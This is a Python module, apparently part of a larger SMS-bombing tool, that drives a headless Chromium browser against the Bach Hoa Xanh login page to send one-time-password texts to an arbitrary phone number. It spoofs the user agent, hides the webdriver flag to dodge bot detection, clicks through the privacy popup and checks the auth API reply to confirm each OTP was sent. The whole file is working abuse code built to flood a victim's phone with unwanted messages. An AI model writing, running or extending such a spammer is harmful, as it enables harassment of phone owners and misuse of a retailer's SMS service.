"""
Bách Hoá Xanh VN OTP spammer — Browser automation with Playwright.
Flow: fill phone → click Tiếp tục → handle privacy popup → OTP sent.
Confirmed working: API auth/aio/sessions triggers OTP.
"""
import time
import random
from loguru import logger
from src.base import BaseSpammer

try:
    from playwright.sync_api import sync_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False


class BhxSpammer(BaseSpammer):
    name = "BachHoaXanh"
    country = "VN"

    _LOGIN_URL = "https://www.bachhoaxanh.com/dang-nhap"

    @staticmethod
    def _format_phone(phone: str) -> str:
        if phone.startswith("+84"):
            return "0" + phone[3:]
        if phone.startswith("84") and len(phone) > 9:
            return "0" + phone[2:]
        return phone

    def send(self, phone: str) -> bool:
        if not HAS_PLAYWRIGHT:
            return False
        formatted = self._format_phone(phone)
        try:
            with sync_playwright() as p:
                browser = p.chromium.launch(
                    headless=True,
                    args=[
                        "--no-sandbox",
                        "--disable-gpu",
                        "--disable-dev-shm-usage",
                        "--disable-blink-features=AutomationControlled",
                        "--disable-extensions",
                        "--no-first-run",
                    ],
                )
                ctx = browser.new_context(
                    user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
                    locale="vi-VN", viewport={"width": 1280, "height": 720},
                )
                ctx.add_init_script("Object.defineProperty(navigator,'webdriver',{get:()=>undefined})")
                page = ctx.new_page()

                # Track the specific API that triggers OTP — must check body code==0
                otp_sent = False
                def on_resp(resp):
                    nonlocal otp_sent
                    if "auth/aio/sessions" in resp.url and resp.status == 200:
                        try:
                            data = resp.json()
                            # BHX real success: code==200, isSuccess==true, flow=='otp'
                            if data.get("isSuccess") is True and data.get("data", {}).get("flow") == "otp":
                                otp_sent = True
                        except Exception:
                            pass
                page.on("response", on_resp)

                page.goto(self._LOGIN_URL, wait_until="domcontentloaded", timeout=40000)
                time.sleep(2)

                # Fill phone
                inp = page.locator("input[placeholder*='Nhập số điện thoại']").first
                if inp.count() == 0:
                    inp = page.locator("input[type='tel'], input[type='text']").first
                if inp.count() == 0 or not inp.is_visible():
                    browser.close()
                    return False

                inp.click()
                inp.type(formatted, delay=60)
                time.sleep(0.5)

                # Click "Tiếp tục" and wait for the OTP API response
                btn = page.locator("button:has-text('Tiếp tục')").first
                try:
                    with page.expect_response(
                        lambda r: "auth/aio/sessions" in r.url,
                        timeout=8000
                    ) as resp_info:
                        btn.click(timeout=5000)

                    resp = resp_info.value
                    try:
                        data = resp.json()
                        otp_sent = data.get("isSuccess") is True and data.get("data", {}).get("flow") == "otp"
                    except Exception:
                        otp_sent = (resp.status == 200)
                except Exception:
                    # Might need privacy popup first — handle it then retry
                    time.sleep(2)
                    agree_all = page.locator("text=Đồng ý với tất cả nội dung trên").first
                    if agree_all.count() > 0 and agree_all.is_visible():
                        agree_all.click()
                        time.sleep(0.3)
                        confirm = page.locator("button:has-text('Xác nhận')").first
                        if confirm.count() > 0:
                            try:
                                with page.expect_response(
                                    lambda r: "auth/aio/sessions" in r.url,
                                    timeout=8000
                                ) as resp_info:
                                    confirm.click(timeout=5000)
                                resp = resp_info.value
                                try:
                                    data = resp.json()
                                    otp_sent = (data.get("code") == 0 and data.get("isSuccess") is True)
                                except Exception:
                                    otp_sent = (resp.status == 200)
                            except Exception:
                                otp_sent = False
                    else:
                        otp_sent = False

                browser.close()
                return otp_sent
        except Exception as e:
            logger.debug(f"[{self.name}] Error: {e}")
            return False
